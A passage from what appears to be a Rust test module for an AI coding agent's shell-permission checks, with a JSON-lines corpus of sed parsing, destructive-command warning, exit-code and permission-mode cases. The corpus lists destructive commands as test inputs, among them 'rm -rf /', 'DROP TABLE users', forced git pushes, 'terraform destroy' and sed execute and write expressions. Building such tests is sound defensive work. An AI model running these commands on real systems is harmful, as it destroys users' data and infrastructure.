["sedEdit",["sed -i s/a/b/\\\\ f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f 'g'",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' 'C:\\Program Files\\x.txt'",{"parsed":{"filePath":"C:\\Program Files\\x.txt","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i \"s/a/b/\" \"C:\\Program Files\\x.txt\"",{"parsed":{"filePath":"C:\\Program Files\\x.txt","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' C:\\\\f",{"parsed":{"filePath":"C:\\f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' \\\\server\\share\\f",{"parsed":{"filePath":"\\serversharef","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' .\\\\f",{"parsed":{"filePath":".\\f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' f.txt;",{"parsed":{"filePath":"f.txt","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' f.txt &",{"parsed":{"filePath":"f.txt","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' f.txt >/dev/null",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f.txt 2>&1",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f.txt < in",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f.txt || true",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f.txt | tee out",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f.txt; echo hi",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i -e 's/a/b/' -e 's/c/d/' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed --expression=s/a/b/ --expression=s/c/d/ -i f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -e 's/a/b/' --expression=s/c/d/ -i f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i -e 's/a/b/' --expression=s/c/d/ f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed --in-place -e 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' 'f' -e",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' 'f' --expression=s/c/d/",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i -e 's/a/b/' 'f' 'g'",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f\n",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' 'f\tg'",{"parsed":{"filePath":"f\tg","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i 's/a/b/' 'f g'",{"parsed":{"filePath":"f g","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",[" sed -i 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["\tsed -i 's/a/b/' f",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed-i 's/a/b/' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' f # trailing",{"parsed":{"filePath":"f","pattern":"a","replacement":"b","flags":"","extendedRegex":false},"isSedInPlaceEdit":true}]]
["sedEdit",["sed -i # c\n 's/a/b/' f",{"parsed":null,"isSedInPlaceEdit":false}]]
["sedEdit",["sed -i 's/a/b/' # f",{"parsed":null,"isSedInPlaceEdit":false}]]
["apply",["hello world","s/hello/hi/","hi world"]]
["apply",["hello world","s/o/0/g","hell0 w0rld"]]
["apply",["a.b & c","s/a\\.b & c/x/","x"]]
["apply",["a\nb\nc","s/^b$/B/m","a\nB\nc"]]
["apply",["AAA","s/a/x/I","xAA"]]
["apply",["foo1 foo2","s/foo/&x/g","foox1 foox2"]]
["apply",["foo","s/o*$/X/","fX"]]
["apply",["abc","s/\\(a\\)/[\\1]/","[\\1]bc"]]
["apply",["abc","s/a\\+/X/","Xbc"]]
["apply",["aab","s/a+/X/","aab"]]
["apply",["a?b","s/a\\?/X/","X?b"]]
["apply",["a+b","s/a+b/X/","X"]]
["apply",["x(y)z","s/(y)/[\\1]/","x[\\1]z"]]
["apply",["a\nb","s/a/b/","b\nb"]]
["apply",["tab\there","s/\\t/T/","tabThere"]]
["apply",["a$b","s/\\$/D/","aDb"]]
["apply",["x{2}","s/x\\{2\\}/Y/","Y"]]
["apply",["abcabc","s/a/X/","Xbcabc"]]
["apply",["abcabc","s/b/Y/g","aYcaYc"]]
["apply",["one two","s/\\(\\w\\+\\) \\(\\w\\+\\)/\\2 \\1/","\\2 \\1"]]
["apply",["a&b","s/&/\\&/g","a&b"]]
["apply",["aaa","s/a\\|b/X/g","XXX"]]
["apply",["a|b","s/a\\|b/X/g","X|X"]]
["apply",["A-b","s/[a-z]/x/","A-x"]]
["apply",["x","s/x/$&$&/","$&$&"]]
["apply",["line1\nline2","s/.*//","\nline2"]]
["apply",["a.b","s/a\\.b/u/","u"]]
["apply",["path/to","s/path\\/to/P/","P"]]
["apply",["{x}","s/{x}/B/","B"]]
["apply",["aaa","s/a{2}/X/","Xa"]]
["apply",["abc","s/b\\|c/Z/g","aZZ"]]
["apply",["na\u00efve","s/\u00ef/i/","naive"]]
["apply",["\uff57x","s/\uff57/w/","wx"]]
["apply",["a","s/a/b/","b"]]
["apply",["A B","s/\\A/A/","A B"]]
["apply",["x","s/[[:alpha:]]/C/","x"]]
["apply",["x","s/x/$1/","$1"]]
["apply",["x","s/x/$$/","$"]]
["apply",["x","s/x/$&/","$&"]]
["apply",["ab","s/(a)(b)/$2$1/","ab"]]
["apply",["a","s/a/$0/","$0"]]
["apply",["x","s/x/$<n>/","$<n>"]]
["apply",["aaa","s/a{1,2}/X/","Xa"]]
["apply",["x]","s/[]]/C/","x]"]]
["apply",["A","s/\\u0041/B/","B"]]
["apply",["1","s/\\1/x/","1"]]
["apply",["x","s/x/a\\/b/","a/b"]]
["apply",["abc","s/b\\B/c/","acc"]]
["apply",["a-b","s/\\-/D/","aDb"]]
["apply",["axb","s/x[\\b]/B/","axb"]]
["apply",["a\tb","s/a[\\s]b/C/","C"]]
["apply",["F","s/[\\x41]/G/","F"]]
["sedValidate",["sed -n '1p' file",{"allowRead":true,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed -n '1,5p;3p' file",{"allowRead":true,"allowWrite":false,"exprs":["1,5p;3p"],"fileArgs":true}]]
["sedValidate",["sed -n 'p' file",{"allowRead":true,"allowWrite":false,"exprs":["p"],"fileArgs":true}]]
["sedValidate",["sed -n 'w out' file",{"allowRead":false,"allowWrite":false,"exprs":["w out"],"fileArgs":true}]]
["sedValidate",["sed -n '1w out' file",{"allowRead":false,"allowWrite":false,"exprs":["1w out"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/' file",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/"],"fileArgs":true}]]
["sedValidate",["sed -E 's/a/b/g' file",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/g"],"fileArgs":true}]]
["sedValidate",["sed -z -n '1p' f",{"allowRead":true,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed -n -e '1p' f",{"allowRead":false,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed -n 'Np' f",{"allowRead":false,"allowWrite":false,"exprs":["Np"],"fileArgs":true}]]
["sedValidate",["sed -n '1,$p' f",{"allowRead":false,"allowWrite":false,"exprs":["1,$p"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/w out' f",{"allowRead":false,"allowWrite":false,"exprs":["s/a/b/w out"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/e' f",{"allowRead":false,"allowWrite":false,"exprs":["s/a/b/e"],"fileArgs":true}]]
["sedValidate",["sed 's/foo/bar/' f > out",{"allowRead":false,"allowWrite":true,"exprs":["s/foo/bar/"],"fileArgs":true}]]
["sedValidate",["sed -e 'w /tmp/x' f",{"allowRead":false,"allowWrite":false,"exprs":["w /tmp/x"],"fileArgs":true}]]
["sedValidate",["sed -ew out f",{"allowRead":false,"allowWrite":false,"exprs":{"throw":"Dangerous flag combination detected"},"fileArgs":true}]]
["sedValidate",["sed -we out f",{"allowRead":false,"allowWrite":false,"exprs":{"throw":"Dangerous flag combination detected"},"fileArgs":true}]]
["sedValidate",["sed 'y/ab/cd/' f",{"allowRead":false,"allowWrite":false,"exprs":["y/ab/cd/"],"fileArgs":true}]]
["sedValidate",["sed '{s/a/b/}' f",{"allowRead":false,"allowWrite":false,"exprs":["{s/a/b/}"],"fileArgs":true}]]
["sedValidate",["sed '1,10w file' f",{"allowRead":false,"allowWrite":false,"exprs":["1,10w file"],"fileArgs":true}]]
["sedValidate",["sed '$!d' f",{"allowRead":false,"allowWrite":false,"exprs":["$!d"],"fileArgs":true}]]
["sedValidate",["sed '/pat/,/end/w out' f",{"allowRead":false,"allowWrite":false,"exprs":["/pat/,/end/w out"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/2g' f",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/2g"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/gg' f",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/gg"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/x' f",{"allowRead":false,"allowWrite":false,"exprs":["s/a/b/x"],"fileArgs":true}]]
["sedValidate",["sed -n '1p' f -i",{"allowRead":false,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed -i 's/a/b/' f",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/'",{"allowRead":true,"allowWrite":true,"exprs":["s/a/b/"],"fileArgs":false}]]
["sedValidate",["sed",{"allowRead":false,"allowWrite":false,"exprs":[],"fileArgs":false}]]
["sedValidate",["sed -n '' f",{"allowRead":false,"allowWrite":false,"exprs":[""],"fileArgs":true}]]
["sedValidate",["grep sed f",{"allowRead":false,"allowWrite":false,"exprs":[],"fileArgs":false}]]
["sedValidate",["sed 's/foo/bar/#comment' f",{"allowRead":false,"allowWrite":false,"exprs":["s/foo/bar/#comment"],"fileArgs":true}]]
["sedValidate",["sed 's/\uff57/a/' f",{"allowRead":false,"allowWrite":false,"exprs":["s/\uff57/a/"],"fileArgs":true}]]
["sedValidate",["sed --expression=s/a/b/ f",{"allowRead":false,"allowWrite":false,"exprs":["s/a/b/"],"fileArgs":true}]]
["sedValidate",["sed --quiet '1p' f",{"allowRead":true,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed --silent '1p' f",{"allowRead":true,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed --posix -n '1p' f",{"allowRead":true,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed --zero-terminated -n '1p' f",{"allowRead":true,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed --regexp-extended 's/a/b/' f",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/"],"fileArgs":true}]]
["sedValidate",["sed -n '1p;;2p' f",{"allowRead":false,"allowWrite":false,"exprs":["1p;;2p"],"fileArgs":true}]]
["sedValidate",["sed -n '1p;2w out' f",{"allowRead":false,"allowWrite":false,"exprs":["1p;2w out"],"fileArgs":true}]]
["sedValidate",["sed -E -n '1p' f",{"allowRead":true,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed -nE '1p' f",{"allowRead":true,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed -En '1p' f",{"allowRead":true,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed -rn '1p' f",{"allowRead":true,"allowWrite":false,"exprs":["1p"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/p' f",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/p"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/4' f",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/4"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/0' f",{"allowRead":false,"allowWrite":false,"exprs":["s/a/b/0"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/12' f",{"allowRead":false,"allowWrite":false,"exprs":["s/a/b/12"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/gpimIM' f",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/gpimIM"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/pg' f",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/pg"],"fileArgs":true}]]
["sedValidate",["sed -e 's/a/b/' 's/c/d/' f",{"allowRead":false,"allowWrite":false,"exprs":["s/a/b/"],"fileArgs":true}]]
["sedValidate",["sed '/x/p' f",{"allowRead":false,"allowWrite":false,"exprs":["/x/p"],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/ ' f",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/ "],"fileArgs":true}]]
["sedValidate",["sed 's/a/b/' ''",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/"],"fileArgs":true}]]
["sedValidate",["sed --in-place 's/a/b/' f",{"allowRead":false,"allowWrite":true,"exprs":["s/a/b/"],"fileArgs":true}]]
["sedValidate",["sed -e",{"allowRead":false,"allowWrite":false,"exprs":[],"fileArgs":false}]]
["sedValidate",["sed -e 's/a/b/'",{"allowRead":false,"allowWrite":false,"exprs":["s/a/b/"],"fileArgs":false}]]
["sedValidate",["sed 'd' f",{"allowRead":false,"allowWrite":false,"exprs":["d"],"fileArgs":true}]]
["sedValidate",["sed '2q' f",{"allowRead":false,"allowWrite":false,"exprs":["2q"],"fileArgs":true}]]
["sedConstraints",["sed -n '1p' file","default",{"behavior":"passthrough","message":"No dangerous sed operations detected"}]]
["sedConstraints",["sed -n '1p' file","acceptEdits",{"behavior":"ask","message":"sed command requires approval (contains potentially dangerous operations)","decisionReason":{"type":"other","reason":"sed command contains operations that require explicit approval (e.g., write commands, execute commands)"}}]]
["sedConstraints",["sed -n '1,5p;3p' file","default",{"behavior":"passthrough","message":"No dangerous sed operations detected"}]]
["sedConstraints",["sed -n '1,5p;3p' file","acceptEdits",{"behavior":"ask","message":"sed command requires approval (contains potentially dangerous operations)","decisionReason":{"type":"other","reason":"sed command contains operations that require explicit approval (e.g., write commands, execute commands)"}}]]
["sedConstraints",["sed 's/a/b/' file","default",{"behavior":"ask","message":"sed command requires approval (contains potentially dangerous operations)","decisionReason":{"type":"other","reason":"sed command contains operations that require explicit approval (e.g., write commands, execute commands)"}}]]
["sedConstraints",["sed 's/a/b/' file","acceptEdits",{"behavior":"passthrough","message":"No dangerous sed operations detected"}]]
["sedConstraints",["ls | sed 'w out' f","default",{"behavior":"ask","message":"sed command requires approval (contains potentially dangerous operations)","decisionReason":{"type":"other","reason":"sed command contains operations that require explicit approval (e.g., write commands, execute commands)"}}]]
["sedConstraints",["echo x && sed 's/a/b/e' f","default",{"behavior":"ask","message":"sed command requires approval (contains potentially dangerous operations)","decisionReason":{"type":"other","reason":"sed command contains operations that require explicit approval (e.g., write commands, execute commands)"}}]]
["sedConstraints",["grep sed f","default",{"behavior":"passthrough","message":"No dangerous sed operations detected"}]]
["isPrint",["p",true]]
["isPrint",["1p",true]]
["isPrint",["1,5p",true]]
["isPrint",["10,200p",true]]
["isPrint",["w file",false]]
["isPrint",["e cmd",false]]
["isPrint",["2",false]]
["isPrint",["",false]]
["isPrint",["1,2,3p",false]]
["isPrint",["p;2p",false]]
["linePrinting",[["1p"],"sed -n 1p f",true]]
["linePrinting",[["1,2p"],"sed -n 1,2p f",true]]
["linePrinting",[["1p"],"sed 1p f",false]]
["linePrinting",[["1p"],"sed -n 1p f",true]]
["linePrinting",[["1p;2p"],"sed -n 1p;2p f",true]]
["linePrinting",[["1p"],"sed -n -E 1p f",true]]
["destructive",["git reset --hard HEAD","Note: may discard uncommitted changes"]]
["destructive",["git reset HEAD",null]]
["destructive",["git push --force origin main","Note: may overwrite remote history"]]
["destructive",["git push -f","Note: may overwrite remote history"]]
["destructive",["git push origin main",null]]
["destructive",["git push --force-with-lease","Note: may overwrite remote history"]]
["destructive",["git clean -fd","Note: may permanently delete untracked files"]]
["destructive",["git clean -nfd",null]]
["destructive",["git clean --dry-run -f",null]]
["destructive",["git clean -f","Note: may permanently delete untracked files"]]
["destructive",["git checkout .","Note: may discard all working tree changes"]]
["destructive",["git checkout -- .","Note: may discard all working tree changes"]]
["destructive",["git checkout . && echo done","Note: may discard all working tree changes"]]
["destructive",["git restore .","Note: may discard all working tree changes"]]
["destructive",["git stash drop","Note: may permanently remove stashed changes"]]
["destructive",["git stash",null]]
["destructive",["git stash clear","Note: may permanently remove stashed changes"]]
["destructive",["git branch -D feat","Note: may force-delete a branch"]]
["destructive",["git branch -d feat",null]]
["destructive",["git commit --no-verify -m x","Note: may skip safety hooks"]]
["destructive",["git commit --amend","Note: may rewrite the last commit"]]
["destructive",["git commit -m x --amend","Note: may rewrite the last commit"]]
["destructive",["git merge --no-verify x","Note: may skip safety hooks"]]
["destructive",["git push --no-verify","Note: may skip safety hooks"]]
["destructive",["rm -rf /tmp/x","Note: may recursively force-remove files"]]
["destructive",["rm -fr /tmp/x","Note: may recursively force-remove files"]]
["destructive",["rm -r dir","Note: may recursively remove files"]]
["destructive",["rm -f file","Note: may force-remove files"]]
["destructive",["rm file",null]]
["destructive",["echo hi; rm -rf /","Note: may recursively force-remove files"]]
["destructive",["echo hi|rm -f x","Note: may force-remove files"]]
["destructive",["DROP TABLE users","Note: may drop or truncate database objects"]]
["destructive",["drop table users","Note: may drop or truncate database objects"]]
["destructive",["TRUNCATE DATABASE foo","Note: may drop or truncate database objects"]]
["destructive",["delete from users","Note: may delete all rows from a database table"]]
["destructive",["DELETE FROM users WHERE id=1",null]]
["destructive",["DELETE FROM users;","Note: may delete all rows from a database table"]]
["destructive",["DELETE FROM users'","Note: may delete all rows from a database table"]]
["destructive",["kubectl delete pod x","Note: may delete Kubernetes resources"]]
["destructive",["terraform destroy","Note: may destroy Terraform infrastructure"]]
["destructive",["echo destructive",null]]
["destructive",["npm run destroy",null]]
["destructive",["git diff --stat",null]]
["destructive",["rmdir x",null]]
["destructive",["sed -i s/a/b/ f",null]]
["interpret",["grep pat file",0,{"isError":false}]]
["interpret",["grep pat file",1,{"isError":false,"message":"No matches found"}]]
["interpret",["grep pat file",2,{"isError":true}]]
["interpret",["rg pat",1,{"isError":false,"message":"No matches found"}]]
["interpret",["find . -name x",1,{"isError":false,"message":"Some directories were inaccessible"}]]
["interpret",["find . -name x",2,{"isError":true}]]
["interpret",["diff a b",1,{"isError":false,"message":"Files differ"}]]
["interpret",["diff a b",0,{"isError":false}]]
["interpret",["test -f x",1,{"isError":false,"message":"Condition is false"}]]
["interpret",["[ -f x ]",1,{"isError":false,"message":"Condition is false"}]]
["interpret",["wc -l f",1,{"isError":true,"message":"Command failed with exit code 1"}]]
["interpret",["cat f && grep pat f",1,{"isError":false,"message":"No matches found"}]]
["interpret",["sed -n 1p f | grep pat",1,{"isError":false,"message":"No matches found"}]]
["interpret",["CMD=1 grep pat f",1,{"isError":true,"message":"Command failed with exit code 1"}]]
["interpret",["",1,{"isError":true,"message":"Command failed with exit code 1"}]]
["interpret",["grep pat f; true",1,{"isError":true,"message":"Command failed with exit code 1"}]]
["interpret",["grep pat f | wc -l",1,{"isError":true,"message":"Command failed with exit code 1"}]]
["interpret",["\"grep\" pat f",1,{"isError":true,"message":"Command failed with exit code 1"}]]
["interpret",["/usr/bin/grep pat f",1,{"isError":true,"message":"Command failed with exit code 1"}]]
["interpret",["grep pat f > out",1,{"isError":false,"message":"No matches found"}]]
["mode",["mkdir -p x","acceptEdits",{"behavior":"allow","updatedInput":{"command":"mkdir -p x"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["mkdir -p x","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mkdir -p x","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mkdir -p x","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["touch a b","acceptEdits",{"behavior":"allow","updatedInput":{"command":"touch a b"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["touch a b","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["touch a b","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["touch a b","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["rm f","acceptEdits",{"behavior":"allow","updatedInput":{"command":"rm f"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["rm f","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["rm f","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["rm f","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["rmdir d","acceptEdits",{"behavior":"allow","updatedInput":{"command":"rmdir d"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["rmdir d","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["rmdir d","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["rmdir d","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mv a b","acceptEdits",{"behavior":"allow","updatedInput":{"command":"mv a b"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["mv a b","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mv a b","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mv a b","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["cp a b","acceptEdits",{"behavior":"allow","updatedInput":{"command":"cp a b"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["cp a b","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["cp a b","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["cp a b","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["sed -i s/a/b/ f","acceptEdits",{"behavior":"allow","updatedInput":{"command":"sed -i s/a/b/ f"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["sed -i s/a/b/ f","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["sed -i s/a/b/ f","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["sed -i s/a/b/ f","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["echo hi","acceptEdits",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["echo hi","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["echo hi","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["echo hi","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["ls && mkdir x","acceptEdits",{"behavior":"allow","updatedInput":{"command":"mkdir x"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["ls && mkdir x","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["ls && mkdir x","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["ls && mkdir x","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["ls && echo hi","acceptEdits",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["ls && echo hi","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["ls && echo hi","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["ls && echo hi","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mkdir x && rm y","acceptEdits",{"behavior":"allow","updatedInput":{"command":"mkdir x"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["mkdir x && rm y","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mkdir x && rm y","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mkdir x && rm y","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["","acceptEdits",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["  ","acceptEdits",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["  ","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["  ","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["  ","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["SED x","acceptEdits",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["SED x","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["SED x","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["SED x","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mkdir x | rm y","acceptEdits",{"behavior":"allow","updatedInput":{"command":"mkdir x"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["mkdir x | rm y","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mkdir x | rm y","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["mkdir x | rm y","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["ls ; touch z","acceptEdits",{"behavior":"allow","updatedInput":{"command":"touch z"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["ls ; touch z","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["ls ; touch z","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["ls ; touch z","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["cd sub && cp a b","acceptEdits",{"behavior":"allow","updatedInput":{"command":"cp a b"},"decisionReason":{"type":"mode","mode":"acceptEdits"}}]]
["mode",["cd sub && cp a b","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["cd sub && cp a b","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["cd sub && cp a b","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["Mkdir x","acceptEdits",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["Mkdir x","default",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["Mkdir x","plan",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["Mkdir x","auto",{"behavior":"passthrough","message":"No mode-specific validation required"}]]
["mode",["rm -rf x","bypassPermissions",{"behavior":"passthrough","message":"Bypass mode is handled in main permission flow"}]]
["mode",["rm -rf x","dontAsk",{"behavior":"passthrough","message":"DontAsk mode is handled in main permission flow"}]]
["autoAllowed",["acceptEdits",["mkdir","touch","rm","rmdir","mv","cp","sed"]]]
["autoAllowed",["default",[]]]
"##;

    fn mode_of(name: &str) -> PermissionMode {
        match name {
            "acceptEdits" => PermissionMode::AcceptEdits,
            "plan" => PermissionMode::Plan,
            "auto" => PermissionMode::Auto,
            "bypassPermissions" => PermissionMode::BypassPermissions,
            "dontAsk" => PermissionMode::DontAsk,
            _ => PermissionMode::Default,
        }
    }

    fn semantics_rows(kind: &str) -> Vec<Vec<serde_json::Value>> {
        CORPUS_SEMANTICS
            .lines()
            .filter(|line| !line.is_empty())
            .map(|line| serde_json::from_str(line).unwrap())
            .filter(|row: &Vec<serde_json::Value>| row[0] == kind)
            .collect()
    }

    #[test]
    fn sed_edit_parser_matches_the_legacy_corpus() {
        let rows = semantics_rows("sedEdit");
        for row in &rows {
            let command = row[1][0].as_str().unwrap();
            let expected = &row[1][1];
            let parsed = parse_sed_edit_command(command);
            assert_eq!(
                parsed.map(|info| serde_json::to_value(info).unwrap()),
                match expected["parsed"] {
                    serde_json::Value::Null => None,
                    ref other => Some(other.clone()),
                },
                "input {command:?}"
            );
            assert_eq!(
                serde_json::Value::Bool(is_sed_in_place_edit(command)),
                expected["isSedInPlaceEdit"],
                "input {command:?}"
            );
        }
        assert_eq!(rows.len(), 121, "sedEdit corpus size");
    }

    /// The accepted shapes stay narrow: one `-e`/positional expression, `-i`,
    /// and exactly one file. Quoted Windows paths survive tokenisation
    /// verbatim (the unquoted backslash form is shell-quote's, pinned by the
    /// corpus above), while every compound or unsupported spelling stays out
